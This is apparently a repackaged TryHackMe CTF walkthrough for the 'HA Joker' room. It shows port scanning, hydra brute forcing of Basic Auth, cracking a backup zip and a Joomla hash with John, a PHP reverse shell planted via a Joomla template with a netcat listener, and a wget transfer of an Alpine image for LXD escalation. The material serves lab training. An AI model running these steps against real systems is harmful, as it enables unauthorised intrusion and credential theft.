# HA Joker CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFF0B57AFC4D673F`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/HA Joker CTF.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/HA%20Joker%20CTF.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

"Batman hits Joker."* A guided walkthrough room themed around the Dark Knight — not a classic user.txt / root.txt boot-to-root, but a 19-question path through enumeration, credential cracking, Joomla exploitation, and container-based privilege escalation. Objectives: Enumerate Apache services on two HTTP ports Gain a shell as www-data via Joomla Escalate to root through LXD group membership Complete all guided questions on TryHackMe

## Concept

"Batman hits Joker."* A guided walkthrough room themed around the Dark Knight — not a classic user.txt / root.txt boot-to-root, but a 19-question path through enumeration, credential cracking, Joomla exploitation, and container-based privilege escalation. Objectives: Enumerate Apache services on two HTTP ports Gain a shell as www-data via Joomla Escalate to root through LXD group membership Complete all guided questions on TryHackMe

## Objective

Reproduce the documented solution for HA Joker CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Port 80 — Unauthenticated Web
- Port 80 — Unauthenticated Web (command 2)
- Port 8080 — Basic Auth & Joomla CMS

## Tools

nmap, gobuster, dirb, nikto, wget, netcat, python, file, john, hydra, git

## Phases

### recon: Reconnaissance

Deploy the machine, note the IP, and run a full port scan:

```bash
sudo nmap -p- -sV -sC -T4
```

### analysis: Port 80 — Unauthenticated Web

Browse http:/// — a Joker-themed landing page. Directory enumeration: secret.txt excerpt:

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirb/common.txt -x txt,php,html
```

### analysis: Port 80 — Unauthenticated Web (command 2)

Browse http:/// — a Joker-themed landing page. Directory enumeration: secret.txt excerpt:

Documented artifact:
Batman hits Joker.
Joker: "Bats you may be a rock but you won't break me." (Laughs!)
Batman: "I will break you with this rock. You made a mistake now."
Joker: "This is one of your 100 poor jokes, when will you get a sense of humor bats! You are dumb as a rock."
Joker: "HA! HA! HA! HA! HA! HA! HA! HA! HA! HA! HA! HA!"

### analysis: Port 8080 — Basic Auth & Joomla CMS

Port 8080 requires HTTP Basic Authentication. The theme points to username joker: After login, the site is a Joomla CMS blog. Authenticated Nikto scan: Key findings: /administrator/ — Joomla admin panel /backup.zip — password-protected backup archive /robots.txt — lists sensitive directories

```bash
hydra -l joker -P /usr/share/wordlists/rockyou.txt  -s 8080 http-get
```

### analysis: Port 8080 — Basic Auth & Joomla CMS (command 2)

Port 8080 requires HTTP Basic Authentication. The theme points to username joker: After login, the site is a Joomla CMS blog. Authenticated Nikto scan: Key findings: /administrator/ — Joomla admin panel /backup.zip — password-protected backup archive /robots.txt — lists sensitive directories

```bash
nikto -host http://:8080/ -id joker:
```

### exfiltration: Backup Extraction & Database Dump

Download backup.zip, extract the hash, and crack with John: The ZIP password matches the Basic Auth password — worth noting for later questions. Inside: db/joomladb.sql — full Joomla database dump. Search the SQL dump for the superuser entry and crack the bcrypt hash: Use the recovered credentials to log into http://:8080/administrator/.

```bash
zip2john backup.zip > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
unzip backup.zip
```

### exfiltration: Backup Extraction & Database Dump (command 2)

Download backup.zip, extract the hash, and crack with John: The ZIP password matches the Basic Auth password — worth noting for later questions. Inside: db/joomladb.sql — full Joomla database dump. Search the SQL dump for the superuser entry and crack the bcrypt hash: Use the recovered credentials to log into http://:8080/administrator/.

```bash
john hash_joomla --wordlist=/usr/share/wordlists/rockyou.txt
```

### exploitation: Initial Access — Reverse Shell

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector.

```bash
nc -lvnp 4444
```

### exploitation: Initial Access — Reverse Shell (command 2)

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector.

Documented artifact:
http://:8080/templates/protostar/shell.php

### exploitation: Initial Access — Reverse Shell (command 3)

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# CTRL+Z → stty raw -echo; fg
export TERM=xterm
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data),115(lxd)
```

### analysis: Transfer image to target

On attack machine: On target (/tmp):

```bash
python3 -m http.server 8000
```

### analysis: Transfer image to target (command 2)

On attack machine: On target (/tmp):

```bash
wget http://:8000/alpine-v3.13-x86_64-*.tar.gz
```

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/HA Joker CTF.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/HA%20Joker%20CTF.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
